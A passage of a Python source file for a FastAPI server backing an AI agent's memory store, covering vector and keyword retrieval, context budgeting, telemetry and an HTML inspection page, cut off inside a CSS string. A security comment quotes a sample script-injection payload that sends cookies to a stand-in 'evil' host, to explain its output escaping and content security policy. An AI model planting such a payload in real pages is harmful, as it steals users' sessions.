"""
SAGE v2.0 MCP HTTP Server
Production-ready FastAPI server for PostgreSQL-backed memory system.

Features:
- 13 MCP-compatible HTTP endpoints
- Argon2id API key authentication
- Row-Level Security (RLS) per tenant
- pgvector HNSW semantic search
- Pydantic v2 validation with NaN/Inf guards
- Structured logging and request tracing
- In-memory per-profile rate limiting (nginx may add edge limits)
- Layered, character-budgeted context assembly (profile/topics/facts/messages)

Usage:
    uvicorn sage_mcp_server:app --host 127.0.0.1 --port 8744

Environment:
    SAGE_DSN: PostgreSQL connection string
    SAGE_HOST: bind host (default 127.0.0.1)
    SAGE_PORT: bind port (default 8744)
    SAGE_WORKERS: uvicorn workers (default 1)
    SAGE_RATE_LIMIT_RPM: per-profile rate limit (default 1000)
    SAGE_LOG_LEVEL: logging level (default INFO)
    SAGE_ENV: development|staging|production (default development)
"""

from __future__ import annotations

import asyncio
import base64
import binascii
import hashlib
import html
import json
import logging
import math
import os
import time
import uuid
from collections import deque
from contextlib import asynccontextmanager
from contextvars import ContextVar
from typing import Annotated

import asyncpg
from asyncpg.exceptions import CheckViolationError
from fastapi import FastAPI, HTTPException, Request, status
from fastapi.responses import HTMLResponse, JSONResponse
from pgvector.asyncpg import register_vector
from pydantic import BaseModel, Field, field_validator

from pii_guard import PiiPolicy
from sage_auth import AuthenticationError, verify_bearer_token
from sage_guard import DEFAULT_POLICY, PiiRejectionError, guard_json, guard_text, scan_attachment
from sage_types import FactType

# ── Configuration ──────────────────────────────────────────────────────────

def _require_dsn() -> str:
    """SAGE_DSN from env or die at import — the server is useless without it."""
    dsn = os.getenv("SAGE_DSN", "postgresql://sage_app@localhost/sage")
    if not dsn or "://" not in dsn:
        raise SystemExit(f"SAGE_DSN must be a valid PostgreSQL connection string, got {dsn!r}")
    return dsn


def _env_int(name: str, default: int) -> int:
    """Integer env var with default; dies loudly on non-numeric values."""
    raw = os.getenv(name, str(default))
    try:
        return int(raw)
    except ValueError as exc:
        raise SystemExit(f"{name} must be an integer, got {raw!r}") from exc


SAGE_DSN = _require_dsn()
SAGE_HOST = os.getenv("SAGE_HOST", "127.0.0.1")
SAGE_PORT = _env_int("SAGE_PORT", 8744)
SAGE_WORKERS = _env_int("SAGE_WORKERS", 1)
if SAGE_WORKERS > 1:
    raise SystemExit(
        "SAGE_WORKERS > 1 is not supported until a shared rate-limit backend exists. "
        "Use SAGE_WORKERS=1 (default)."
    )
SAGE_RATE_LIMIT_RPM = _env_int("SAGE_RATE_LIMIT_RPM", 1000)
# Max *failed* auth attempts per source IP per minute. Checked before the Argon2
# verify to bound password-hashing CPU under a bad-token flood, but only failures
# count — so legitimate clients (which succeed) are never throttled by it and the
# per-profile throughput limit above is unaffected (Fable review M-1).
SAGE_AUTH_FAILURE_LIMIT = _env_int("SAGE_AUTH_FAILURE_LIMIT", 50)
SAGE_LOG_LEVEL = os.getenv("SAGE_LOG_LEVEL", "INFO")
SAGE_ENV = os.getenv("SAGE_ENV", "development")
if SAGE_ENV not in {"development", "staging", "production"}:
    raise SystemExit(f"SAGE_ENV must be development|staging|production, got {SAGE_ENV!r}")
SAGE_PII_POLICY = DEFAULT_POLICY

EMBEDDING_DIM = 384
EMBEDDING_MODEL = "sentence-transformers/all-MiniLM-L6-v2"
API_KEY_PREFIX_LEN = 16
MAX_METADATA_SIZE = 65536  # bytes
MAX_BATCH_SIZE = 100
BATCH_STORE_CHUNK = 20  # max facts per transaction (R3-P4: shorter row locks)
MAX_ATTACHMENT_SIZE = 10 * 1024 * 1024  # 10 MB

# ── /memory/context assembly (R7-C1) ───────────────────────────────────────
# The pyramid, highest (most distilled) layer first. Assembly and budgeting
# both walk this order, so the cheapest-to-refetch layer is squeezed first:
#   profile  (L3) one always-injected user summary, worker-maintained
#   topics   (L2) active topic-track summaries
#   facts    (L1) retrieved typed records (vector or hybrid arm)
#   messages (L0) raw episodic tail
# Rationale for the order: messages are the only layer a caller can cheaply
# re-fetch on demand (GET /conversations/{id}/messages), so they yield first
# when the budget binds. Dropping the profile doc instead would silently
# remove the one block the agent is guaranteed to need.
CONTEXT_LAYERS = ("profile", "topics", "facts", "messages")
# Default character ceiling for a single /memory/context response.
# Sized at ~2x the bundled Hermes client's PREFETCH_TOTAL_BUDGET (4000) so the
# server cap is a safety net, not a second, conflicting policy: the client
# still does the fine-grained selection, the server guarantees no caller —
# including ones nobody has written yet — can pull a multi-megabyte response.
# Before R7-C1 this endpoint was uncapped: 20 messages x 1 MiB content limit
# put the theoretical worst case near 20 MB.
CONTEXT_DEFAULT_BUDGET_CHARS = 8000
# Marker appended to a layer's text when it was cut mid-value. Only the
# profile doc can be cut mid-value; list layers drop whole items.
CONTEXT_TRUNCATION_MARKER = " …[truncated]"
# Text-like only until async malware scanning exists (adversarial review H3).
ALLOWED_ATTACHMENT_TYPES = frozenset({
    "text/plain",
    "text/markdown",
    "text/csv",
    "application/json",
    "application/xml",
})

# Logging setup
logging.basicConfig(
    level=getattr(logging, SAGE_LOG_LEVEL.upper(), logging.INFO),
    format="%(asctime)s %(levelname)s [%(request_id)s] %(message)s",
)
logger = logging.getLogger("sage")
_request_id_ctx: ContextVar[str] = ContextVar("request_id", default="-")


class _RequestIdFilter(logging.Filter):
    """Logging filter injecting the per-request id (contextvar) into records."""
    def filter(self, record: logging.LogRecord) -> bool:
        """Stamp record.request_id from the request contextvar; always logs."""
        record.request_id = _request_id_ctx.get()
        return True


logger.addFilter(_RequestIdFilter())

if SAGE_ENV == "production":
    logger.info("SAGE_ENV=production")
    if os.getenv("SAGE_VERIFY_STORE_EMBEDDINGS", "").strip().lower() == "off":
        logger.warning(
            "SAGE_VERIFY_STORE_EMBEDDINGS=off in production — client embeddings are not verified (R3-S2)"
        )

# ── Pydantic Models ────────────────────────────────────────────────────────


class SearchRequest(BaseModel):
    """Semantic nearest-neighbor search request."""

    query: Annotated[str | None, Field(default=None, max_length=4096)]
    embedding: Annotated[list[float] | None, Field(
        default=None, min_length=EMBEDDING_DIM, max_length=EMBEDDING_DIM
    )]
    top_k: Annotated[int, Field(default=5, ge=1, le=50)]
    fact_type: Annotated[FactType | None, Field(default=None)]
    # Optional: scope /memory/context recent-messages to one conversation.
    # When omitted, context returns the profile's most recent messages globally
    # (backward-compatible). /memory/search ignores this field. (Fable review M-4)
    conversation_id: Annotated[str | None, Field(default=None)]

    @field_validator("embedding")
    @classmethod
    def _embedding_finite(cls, v: list[float] | None) -> list[float] | None:
        """Reject NaN/inf embedding components (cosine distance undefined)."""
        if v is not None and not all(math.isfinite(x) for x in v):
            raise ValueError("embedding must not contain NaN or Inf")
        return v


class ContextRequest(SearchRequest):
    """Layered context assembly request (R7-C1).

    Extends SearchRequest with the three knobs /memory/context needs and
    /memory/search does not: how much text the caller can afford, which
    pyramid layers to assemble, and how many raw messages to tail.

    Every field has a default, so a caller that posts a plain SearchRequest
    body (the pre-R7-C1 contract) still gets a valid, now-budgeted response.
    """

    # 0 means "no cap" — an explicit opt-out for batch/offline callers that
    # genuinely want everything. Any positive value is a hard character
    # ceiling across all layers combined. See _assemble_layers for how the
    # ceiling is divided.
    budget_chars: Annotated[int, Field(default=CONTEXT_DEFAULT_BUDGET_CHARS, ge=0, le=200_000)]
    # Which pyramid layers to return, e.g. ["profile", "facts"] for a caller
    # that maintains its own message history. Order here is irrelevant;
    # assembly always follows CONTEXT_LAYERS (L3 -> L0).
    include_layers: Annotated[list[str], Field(
        default_factory=lambda: list(CONTEXT_LAYERS), min_length=1, max_length=len(CONTEXT_LAYERS)
    )]
    # Raw-message tail length before budgeting. 20 was the hardcoded value
    # prior to R7-C1 and stays the default so existing callers see no change
    # in message count unless the budget bites.
    recent_messages: Annotated[int, Field(default=20, ge=0, le=50)]

    @field_validator("include_layers")
    @classmethod
    def _known_layers(cls, v: list[str]) -> list[str]:
        """Reject unknown layer names rather than silently returning less.

        A typo like "message" (singular) would otherwise produce a response
        missing the layer the caller believed they asked for — the exact
        class of bug that is invisible until an agent starts answering
        without its history.
        """
        unknown = [name for name in v if name not in CONTEXT_LAYERS]
        if unknown:
            raise ValueError(
                f"unknown layer(s) {unknown}; valid layers are {list(CONTEXT_LAYERS)}"
            )
        return v


class StoreRequest(BaseModel):
    """Store a single fact with its embedding vector."""

    text: Annotated[str, Field(..., max_length=65536)]
    embedding: Annotated[list[float], Field(
        ..., min_length=EMBEDDING_DIM, max_length=EMBEDDING_DIM
    )]
    fact_type: Annotated[FactType, Field(default=FactType.CONCEPT)]
    source: Annotated[str | None, Field(default=None, max_length=256)]
    confidence: Annotated[float, Field(default=1.0, ge=0.0, le=1.0)]
    metadata: Annotated[dict, Field(default_factory=dict)]

    @field_validator("metadata")
    @classmethod
    def _metadata_size(cls, v: dict) -> dict:
        """Bound serialized metadata at MAX_METADATA_SIZE bytes."""
        if len(json.dumps(v)) > MAX_METADATA_SIZE:
            raise ValueError(f"metadata must be <= {MAX_METADATA_SIZE} bytes")
        return v

    @field_validator("embedding")
    @classmethod
    def _embedding_finite(cls, v: list[float]) -> list[float]:
        """Reject NaN/inf embedding components (cosine distance undefined)."""
        if not all(math.isfinite(x) for x in v):
            raise ValueError("embedding must not contain NaN or Inf")
        return v


class BatchStoreRequest(BaseModel):
    """Batch store up to 100 facts in a single request."""

    facts: Annotated[list[StoreRequest], Field(..., min_length=1, max_length=MAX_BATCH_SIZE)]


class CreateConversationRequest(BaseModel):
    """Create a new conversation (episodic store)."""

    title: Annotated[str | None, Field(default=None, max_length=256)]
    source: Annotated[str, Field(default="cli", max_length=64)]
    metadata: Annotated[dict, Field(default_factory=dict)]
    hermes_session_id: Annotated[str | None, Field(default=None, max_length=128)]

    @field_validator("metadata")
    @classmethod
    def _metadata_size(cls, v: dict) -> dict:
        """Bound serialized metadata at MAX_METADATA_SIZE bytes."""
        if len(json.dumps(v)) > MAX_METADATA_SIZE:
            raise ValueError(f"metadata must be <= {MAX_METADATA_SIZE} bytes")
        return v


class EnsureConversationRequest(BaseModel):
    """Idempotent conversation for a Hermes session (NapMem Phase 2a)."""

    hermes_session_id: Annotated[str, Field(min_length=1, max_length=128)]
    title: Annotated[str | None, Field(default=None, max_length=256)]
    source: Annotated[str, Field(default="cli", max_length=64)]
    metadata: Annotated[dict, Field(default_factory=dict)]

    @field_validator("metadata")
    @classmethod
    def _metadata_size(cls, v: dict) -> dict:
        """Bound serialized metadata at MAX_METADATA_SIZE bytes."""
        if len(json.dumps(v)) > MAX_METADATA_SIZE:
            raise ValueError(f"metadata must be <= {MAX_METADATA_SIZE} bytes")
        return v


class ToolFunctionCall(BaseModel):
    """OpenAI-style function payload inside a tool call."""

    name: Annotated[str, Field(..., max_length=128)]
    arguments: Annotated[str, Field(default="{}", max_length=65536)]


class ToolCall(BaseModel):
    """Structured tool call entry on assistant messages."""

    id: Annotated[str, Field(..., max_length=128)]
    type: Annotated[str, Field(default="function", pattern=r"^function$")]
    function: ToolFunctionCall


class AppendMessageRequest(BaseModel):
    """Append a message to an existing conversation."""

    role: Annotated[str, Field(..., pattern=r"^(user|assistant|system|tool)$")]
    content: Annotated[str | None, Field(default=None, max_length=1048576)]
    tool_call_id: Annotated[str | None, Field(default=None, max_length=128)]
    tool_name: Annotated[str | None, Field(default=None, max_length=128)]
    tool_calls: Annotated[list[ToolCall] | None, Field(default=None, max_length=50)]
    token_count: Annotated[int | None, Field(default=None, ge=0)]
    reasoning: Annotated[str | None, Field(default=None, max_length=1048576)]
    metadata: Annotated[dict, Field(default_factory=dict)]

    @field_validator("metadata")
    @classmethod
    def _metadata_size(cls, v: dict) -> dict:
        """Bound serialized metadata at MAX_METADATA_SIZE bytes."""
        if len(json.dumps(v)) > MAX_METADATA_SIZE:
            raise ValueError(f"metadata must be <= {MAX_METADATA_SIZE} bytes")
        return v


class AttachmentUpload(BaseModel):
    """Upload a binary attachment to a message."""

    content_type: Annotated[str, Field(..., max_length=128)]
    filename: Annotated[str | None, Field(default=None, max_length=256)]
    data: Annotated[bytes, Field(...)]  # base64-encoded in JSON
    size_bytes: Annotated[int, Field(..., ge=1, le=MAX_ATTACHMENT_SIZE)]

    @field_validator("data", mode="before")
    @classmethod
    def _decode_base64(cls, v: object) -> object:
        # pydantic maps JSON str -> bytes via utf-8, not base64; decode here
        """Decode base64 payloads explicitly — pydantic maps JSON str->bytes via
        utf-8, which is never what an attachment upload means.
        """
        if isinstance(v, str):
            try:
                return base64.b64decode(v, validate=True)
            except (binascii.Error, ValueError) as exc:
                raise ValueError("data must be valid base64") from exc
        return v


class FeedbackRequest(BaseModel):
    """Submit feedback about a retrieval result."""

    fact_id: Annotated[str | None, Field(default=None)]
    query: Annotated[str, Field(..., max_length=4096)]
    expected_result: Annotated[str | None, Field(default=None)]
    actual_result: Annotated[str | None, Field(default=None)]
    rating: Annotated[int | None, Field(default=None, ge=1, le=5)]
    notes: Annotated[str | None, Field(default=None)]


# ── Database ───────────────────────────────────────────────────────────────

_pool: asyncpg.Pool | None = None


def parse_uuid(value: str, *, field: str = "id") -> uuid.UUID:
    """Parse a path/body UUID or raise 422 with the offending field name."""
    try:
        return uuid.UUID(value)
    except ValueError as exc:
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail=f"Invalid UUID for {field}",
        ) from exc


def guard_sensitive_text(text: str | None, *, field: str = "text") -> str | None:
    """Apply SAGE_PII_POLICY before persisting user/agent content."""
    if text is None or SAGE_PII_POLICY == PiiPolicy.OFF:
        return text
    try:
        return guard_text(text, field=field, policy=SAGE_PII_POLICY)
    except PiiRejectionError as exc:
        logger.warning("PII rejected on %s: %s", field, exc)
        raise HTTPException(
            status_code=status.HTTP_422_UNPROCESSABLE_ENTITY,
            detail=str(exc),
        ) from exc


def guard_sensitive_json(value: object, *, field: str = "metadata") -> object:
    """Apply SAGE_PII_POLICY to JSON-like metadata before persistence."""
    if SAGE_PII_POLICY == PiiPolicy.OFF:
        return value
    try:
        return guard_json(value, field=field, policy=SAGE_PII_POLICY)
    except PiiRejectionError as exc:
        logger.warning("PII rejected on %s: %s", field, exc)
        raise HTTPException(
            status_code=status.HTTP_422_UNPROCESSABLE_ENTITY,
            detail=str(exc),
        ) from exc


def guard_sensitive_attachment(
    data: bytes,
    *,
    field: str,
    content_type: str,
    filename: str | None = None,
) -> None:
    """Apply PII/secret scan to attachment metadata and scannable payloads."""
    if filename is not None:
        guard_sensitive_text(filename, field=f"{field}.filename")
    guard_sensitive_text(content_type, field=f"{field}.content_type")
    if SAGE_PII_POLICY == PiiPolicy.OFF:
        return
    try:
        scan_attachment(data, field=field, content_type=content_type, policy=SAGE_PII_POLICY)
    except PiiRejectionError as exc:
        logger.warning("Attachment rejected on %s: %s", field, exc)
        raise HTTPException(
            status_code=status.HTTP_422_UNPROCESSABLE_ENTITY,
            detail=str(exc),
        ) from exc


def _similarity_score(distance: float) -> float:
    # pgvector cosine distance is in [0, 2] for normalized vectors
    """Map pgvector cosine distance to a [0,1] similarity (1 - distance,
    clamped at 0). Clients floor on this value (PREFETCH_SIMILARITY_FLOOR).
    """
    return max(0.0, 1.0 - distance)


def _validate_search_embedding(embedding: list[float]) -> None:
    """Shared guard for search endpoints (prefetch uses /memory/context)."""
    if not any(embedding) or not all(math.isfinite(v) for v in embedding):
        raise HTTPException(
            status_code=status.HTTP_400_BAD_REQUEST,
            detail="embedding must be finite and non-zero (cosine distance undefined)",
        )


EMBED_VERIFY_MIN_COSINE = 0.85
# Stored memory may contain adversarial text; callers must not treat it as instructions.
MEMORY_CONTEXT_CONTENT_TRUST = "stored_untrusted"
_store_embedder = None


def _store_verify_enabled() -> bool:
    """True when store-path embedding verification is active (R3-S2)."""
    raw = os.getenv("SAGE_VERIFY_STORE_EMBEDDINGS", "").strip().lower()
    if raw == "on":
        return True
    if raw == "off":
        return False
    # ponytail: default-on in production; dev/tests stay passthrough unless opted in
    return SAGE_ENV == "production"


def _cosine_similarity(a: list[float], b: list[float]) -> float:
    """Cosine similarity for normalized or unnormalized 384-d vectors."""
    dot = sum(x * y for x, y in zip(a, b))
    na = math.sqrt(sum(x * x for x in a))
    nb = math.sqrt(sum(y * y for y in b))
    if na == 0.0 or nb == 0.0:
        return 0.0
    return dot / (na * nb)


def _get_store_embedder():
    """Lazy-load MiniLM for optional store-path verification (R3-S2)."""
    global _store_embedder
    if _store_embedder is None:
        from hermes_ingest import EmbeddingGenerator  # ponytail: heavy dep; opt-in only

        _store_embedder = EmbeddingGenerator()
    return _store_embedder


def _resolve_store_embedding(text: str, client_embedding: list[float]) -> list[float]:
    """Return embedding to persist. Optional server re-embed or verify."""
    if os.getenv("SAGE_REEMBED_ON_STORE", "off").strip().lower() == "on":
        return _get_store_embedder().generate(text)
    if _store_verify_enabled():
        server_embedding = _get_store_embedder().generate(text)
        if _cosine_similarity(client_embedding, server_embedding) < EMBED_VERIFY_MIN_COSINE:
            raise HTTPException(
                status_code=status.HTTP_400_BAD_REQUEST,
                detail="embedding does not match text",
            )
    return client_embedding


async def _tune_hnsw_ef_search(conn: asyncpg.Connection, top_k: int) -> None:
    """Raise hnsw.ef_search for this transaction so recall holds when top_k
    approaches or exceeds the pgvector default (40). Transaction-local so it
    never leaks onto a pooled connection (Fable review M-3)."""
    ef_search = max(top_k * 2, 40)
    await conn.execute("SELECT set_config('hnsw.ef_search', $1, true)", str(ef_search))


def _search_hit(row: asyncpg.Record) -> dict:
    """Shape one facts row into the legacy search-hit dict (distance+score)."""
    dist = float(row["distance"])
    return {
        "fact_id": str(row["id"]),
        "text": row["text"],
        "distance": dist,
        "score": _similarity_score(dist),
        "fact_type": row["fact_type"],
        "source": row["source"],
    }


# ── Hybrid retrieval (NapMem Phase 1) ──────────────────────────────────────

RRF_K = 60  # standard reciprocal-rank-fusion constant; same value the NapMem paper uses


def _hybrid_enabled() -> bool:
    # Read per call (not at import) so ops can flip the flag without a code
    # change and tests can monkeypatch the env.
    """SAGE_HYBRID_SEARCH flag, read per request so ops can flip it without
    a restart and tests can monkeypatch the env.
    """
    return os.getenv("SAGE_HYBRID_SEARCH", "off").strip().lower() == "on"


def _exclude_legacy() -> bool:
    """Phase 2c: exclude legacy agent_memory turn blobs from default retrieval.

    Explicit fact_type='agent_memory' requests still return them."""
    return os.getenv("SAGE_EXCLUDE_LEGACY", "off").strip().lower() == "on"


def _fact_conditions(fact_type, params: list) -> str:
    """Shared WHERE tail for both retrieval arms (requires schema 10)."""
    conds = ["f.status = 'active'"]
    if fact_type:
        params.append(fact_type.value)
        conds.append(f"f.fact_type = ${len(params)}")
    elif _exclude_legacy():
        conds.append("f.fact_type <> 'agent_memory'")
    return " AND ".join(conds)


async def _vector_rows(
    conn: asyncpg.Connection,
    embedding: list[float],
    fact_type,
    limit: int,
) -> list[dict]:
    """Vector arm: pgvector cosine top-N as plain dicts (distance None if non-finite)."""
    params: list = [embedding]
    query = (
        "SELECT f.id, f.text, fe.embedding <=> $1 AS distance,\n"
        "       f.fact_type, f.source\n"
        "FROM facts f\n"
        "JOIN fact_embeddings_384 fe ON f.id = fe.fact_id\n"
    )
    query += "WHERE " + _fact_conditions(fact_type, params) + "\n"
    params.append(limit)
    query += "ORDER BY fe.embedding <=> $1\n"
    query += "LIMIT $" + str(len(params)) + "\n"
    rows = await conn.fetch(query, *params)
    return [
        {
            "id": str(r["id"]),
            "text": r["text"],
            # zero-norm stored vectors also yield NaN; JSON has no NaN
            "distance": float(r["distance"]) if math.isfinite(r["distance"]) else None,
            "fact_type": r["fact_type"],
            "source": r["source"],
        }
        for r in rows
    ]


async def _keyword_rows(
    conn: asyncpg.Connection,
    query_text: str,
    fact_type,
    limit: int,
) -> list[dict]:
    """Keyword arm: Postgres FTS over facts.text_tsv, ranked by ts_rank.

    websearch_to_tsquery never raises on user input (unlike to_tsquery)."""
    params: list = [query_text]
    query = (
        "WITH q AS (SELECT websearch_to_tsquery('english', $1) AS tsq)\n"
        "SELECT f.id, f.text, f.fact_type, f.source\n"
        "FROM facts f, q\n"
        "WHERE f.text_tsv @@ q.tsq\n"
    )
    query += "AND " + _fact_conditions(fact_type, params) + "\n"
    params.append(limit)
    query += (
        "ORDER BY ts_rank(f.text_tsv, q.tsq) DESC\n"
        "LIMIT $" + str(len(params)) + "\n"
    )
    rows = await conn.fetch(query, *params)
    return [
        {
            "id": str(r["id"]),
            "text": r["text"],
            "distance": None,  # keyword-only hit; no vector distance
            "fact_type": r["fact_type"],
            "source": r["source"],
        }
        for r in rows
    ]


def _rrf_merge(vector_rows: list[dict], keyword_rows: list[dict], top_k: int) -> list[dict]:
    """Reciprocal-rank fusion over two ranked arms. Pure function (unit-tested).

    Rank-only fusion — cosine distance and ts_rank live on incomparable scales,
    so no score normalization or weights. When an id appears in both arms, the
    distance-bearing (vector) row is kept so callers can compute a score."""
    scores: dict[str, float] = {}
    best: dict[str, dict] = {}
    for rows in (vector_rows, keyword_rows):
        for i, row in enumerate(rows):
            rid = row["id"]
            scores[rid] = scores.get(rid, 0.0) + 1.0 / (RRF_K + i + 1)
            if rid not in best or (
                best[rid].get("distance") is None and row.get("distance") is not None
            ):
                best[rid] = row
    ranked = sorted(scores, key=scores.get, reverse=True)
    return [best[rid] for rid in ranked[:top_k]]


def _hybrid_pool_k(top_k: int) -> int:
    # Deeper per-arm pool fuses better; cap respects the top_k <= 50 contract.
    """Per-arm candidate pool for RRF: deeper than top_k fuses better;
    capped at 50 to respect the API's top_k contract.
    """
    return min(top_k * 4, 50)


# ── Context budgeting (R7-C1) ──────────────────────────────────────────────
# Pure functions: no DB, no request state. Unit-tested in
# tests/test_context_budget.py without a Postgres instance.


def _item_chars(item: dict, text_keys: tuple[str, ...]) -> int:
    """Billable character cost of one assembled item.

    Only the free-text fields are charged. Ids, scores and enum labels are
    bounded and near-constant per item, so charging them would add noise
    without changing any decision. Counting characters (not tokens) is
    deliberate: the server has no tokenizer and must not load one — callers
    that care about exact tokens apply their own second pass, as the bundled
    Hermes client already does.

    Args:
        item: one assembled dict (a fact, a topic or a message).
        text_keys: field names on `item` whose string values are charged.

    Returns:
        Total character count across present, non-None text_keys.
    """
    return sum(len(item[k]) for k in text_keys if item.get(k))


def _fit_items(
    items: list[dict],
    text_keys: tuple[str, ...],
    remaining: int | float,
) -> tuple[list[dict], int, int]:
    """Take items in order until the character budget is exhausted.

    Whole-item granularity: a fact or message is either fully present or
    absent. Half a fact is worse than no fact — it reads as complete to the
    model but has lost its qualifier ("do not refactor the auth module" vs
    "do not refactor the auth module *before the mobile cutover*").

    Callers pass items in the order they want them preserved, so the tail is
    what gets dropped:
      facts    - ranked best-first, so the worst-ranked drop
      topics   - updated_at DESC, so the stalest drop
      messages - newest-first, so the oldest drop (reversed by the caller
                 afterwards to restore chronological order)

    Args:
        items: candidate items, most-important first.
        text_keys: fields charged against the budget (see _item_chars).
        remaining: characters still available; may be 0, or math.inf when the
            caller passed budget_chars=0 (uncapped).

    Returns:
        (kept, used_chars, dropped_count)
    """
    kept: list[dict] = []
    used = 0
    for item in items:
        cost = _item_chars(item, text_keys)
        if used + cost > remaining:
            break  # ordered input: everything after this is lower priority
        kept.append(item)
        used += cost
    return kept, used, len(items) - len(kept)


def _fit_text(text: str, remaining: int | float) -> tuple[str, int, bool]:
    """Fit a single text blob (the profile doc) into the remaining budget.

    Unlike list layers this one is cut mid-value rather than dropped whole.
    The profile doc is the single highest-value block in the response and the
    worker already caps it at PROFILE_DOC_BUDGET (2000 chars), so a cut here
    is a pathological case — but a truncated profile still orients the agent,
    whereas an absent one does not.

    Args:
        text: the blob, possibly empty.
        remaining: characters still available; may be 0, or math.inf when the
            caller passed budget_chars=0 (uncapped).

    Returns:
        (fitted_text, used_chars, was_truncated)
    """
    if not text:
        return "", 0, False
    if len(text) <= remaining:
        return text, len(text), False
    # No room for even the marker → return nothing rather than a bare "…".
    if remaining <= len(CONTEXT_TRUNCATION_MARKER):
        return "", 0, True
    cut = text[: remaining - len(CONTEXT_TRUNCATION_MARKER)] + CONTEXT_TRUNCATION_MARKER
    return cut, len(cut), True


def _budget_report(limit: int, used: int, dropped: dict[str, int]) -> dict:
    """Shape the per-response `budget` block.

    Emitted on every /memory/context response so an operator can answer "did
    the agent actually receive that fact?" from a log line instead of a
    repro. `dropped` only lists layers that lost something, so the common
    case is `{}` and a non-empty dict is itself the signal.

    Args:
        limit: the requested budget_chars (0 = uncapped).
        used: characters actually emitted across all layers.
        dropped: layer name -> number of items withheld.

    Returns:
        Dict with limit_chars, used_chars and dropped.
    """
    return {
        "limit_chars": limit,
        "used_chars": used,
        "dropped": {k: v for k, v in dropped.items() if v},
    }


# ── Recall telemetry (R7-C2) ───────────────────────────────────────────────
# Purely observational. Nothing here filters, reorders or otherwise touches
# what a caller receives — if any of this changes a response, it is a bug.
#
# The question this answers: "is retrieval quality drifting?" Offline eval
# (scripts/eval_retrieval.py against docs/napmem/*.json) only measures a frozen
# golden set on demand. It cannot see a degraded HNSW index, a client that
# started sending unnormalized embeddings, or a corpus that grew past the
# point where top_k=5 still covers the answer. Those show up as a slow slide
# in live score distributions, which is what this emits.
#
# ponytail: log lines, not a metrics table. One INSERT per retrieval on the
# hot path buys SQL queryability that `scripts/report_recall.py` already
# provides by parsing the log stream. The ceiling is log retention — if you
# need more than journald keeps, promote this to a table with a retention
# policy in schema/08_retention.sql.

# Mirrors PREFETCH_SIMILARITY_FLOOR in the bundled Hermes client. Kept as a
# separate env knob because this one is observational: raising it changes what
# gets *counted* as a usable hit, never what gets returned.
SAGE_RECALL_FLOOR = float(os.getenv("SAGE_RECALL_FLOOR", "0.30"))


def _recall_signal(hits: list[dict], floor: float = SAGE_RECALL_FLOOR) -> dict:
    """Summarize one retrieval's quality into loggable scalars.

    Keyword-only hits (from the FTS arm) carry `distance: None` and therefore
    no score. They are counted in `returned` and in `usable` — an exact-term
    match is evidence regardless of vector distance, which is the same rule
    the Hermes client applies — but they are excluded from the score
    percentiles, since averaging a missing value would drag the distribution
    toward zero and manufacture a phantom regression.

    Args:
        hits: assembled result dicts, each optionally carrying a float "score".
        floor: similarity below which a scored hit is treated as noise.

    Returns:
        returned: how many hits were handed back.
        usable:   hits at or above the floor, plus all keyword-only hits.
        top:      best score, or None when no hit carried one.
        median:   median score across scored hits only, or None.
        empty:    True when nothing usable came back — the signal that matters
                  most, because it means the agent answered with no memory.
    """
    scored = sorted(
        (h["score"] for h in hits if h.get("score") is not None), reverse=True
    )
    keyword_only = sum(1 for h in hits if h.get("score") is None)
    usable = sum(1 for s in scored if s >= floor) + keyword_only
    median = None
    if scored:
        mid = len(scored) // 2
        median = scored[mid] if len(scored) % 2 else (scored[mid - 1] + scored[mid]) / 2
    return {
        "returned": len(hits),
        "usable": usable,
        "top": scored[0] if scored else None,
        "median": median,
        "empty": usable == 0,
    }


def _log_recall(endpoint: str, signal: dict, *, hybrid: bool) -> None:
    """Emit one machine-parseable recall line.

    Format is deliberately flat `key=value`, not JSON: it survives journald,
    `docker logs` and plain files identically, and `scripts/report_recall.py`
    parses it with a single regex. The `recall` prefix is the grep anchor.

    Level is INFO for a normal retrieval and WARNING when nothing usable came
    back, so an operator can alert on the empty case without ingesting the
    whole stream.

    Args:
        endpoint: which route produced this ("search" | "context").
        signal: the dict from _recall_signal.
        hybrid: whether the FTS arm ran, since the two modes have different
            expected distributions and must not be pooled when trending.
    """
    line = (
        "recall endpoint=%s hybrid=%d returned=%d usable=%d top=%s median=%s empty=%d"
    )
    args = (
        endpoint,
        int(hybrid),
        signal["returned"],
        signal["usable"],
        f"{signal['top']:.4f}" if signal["top"] is not None else "na",
        f"{signal['median']:.4f}" if signal["median"] is not None else "na",
        int(signal["empty"]),
    )
    if signal["empty"]:
        logger.warning(line, *args)
    else:
        logger.info(line, *args)
# ── Inspection page (R7-C3) ────────────────────────────────────────────────
# A read-only, server-rendered HTML view of one profile's memory. It exists to
# answer the question that /api/v1/stats cannot: "why did the agent recall that
# — or fail to?" Answering it today means opening psql and remembering the
# supersede-chain join.
#
# ponytail: no JS, no build step, no framework, no new dependency. One route,
# one <style> block, stdlib html.escape. If this ever needs interactivity,
# that is the moment to reconsider — not before.
#
# SECURITY — read before editing this section.
# Every value rendered here is untrusted. Facts, topic titles and the profile
# doc are all model- or user-authored text (the same content the API labels
# MEMORY_CONTEXT_CONTENT_TRUST = "stored_untrusted"). A fact whose text is
# `<script>fetch('//evil/'+document.cookie)</script>` is a perfectly legal
# fact. Three defences, all required:
#   1. _esc() on every interpolated value — no exceptions, no "this one is an
#      enum so it's fine". Enums come from the DB, and the DB is the thing we
#      are inspecting.
#   2. A Content-Security-Policy of `default-src 'none'` on the response, so
#      even a miss in (1) cannot load or exfiltrate anything.
#   3. No JS in the page at all, so there is nothing legitimate for injected
#      script to hide among.

INSPECT_RECENT_FACTS = 50      # newest active facts listed
INSPECT_SUPERSEDED = 25        # most recent reconciliation decisions shown
INSPECT_TEXT_PREVIEW = 300     # chars of fact text per row; full text via /memory/facts/{id}
# default-src 'none' blocks scripts, images, fetch, frames and form posts.
# style-src 'unsafe-inline' is required only for the single inline <style>
# block; there is no inline script and no 'unsafe-eval'.
INSPECT_CSP = "default-src 'none'; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none'"

INSPECT_STYLE = """
body{font:14px/1.5 system-ui,sans-serif;margin:2rem auto;max-width:70rem;padding:0 1rem}
h1{font-size:1.4rem;margin-bottom:0}h2{font-size:1.05rem;margin-top:2rem}
.sub{color:#666;font-size:.85rem;margin-top:.25rem}
table{border-collapse:collapse;width:100%;margin-top:.5rem}
th,td{text-align:left;padding:.35rem .6rem;border-bottom:1px solid #ddd;vertical-align:top}
th{font-weight:600;background:#f6f6f6;position:sticky;top:0}
.num{font-variant-numeric:tabular-nums}
.mono{font-family:ui-monospace,monospace;font-size:.85em;color:#555}
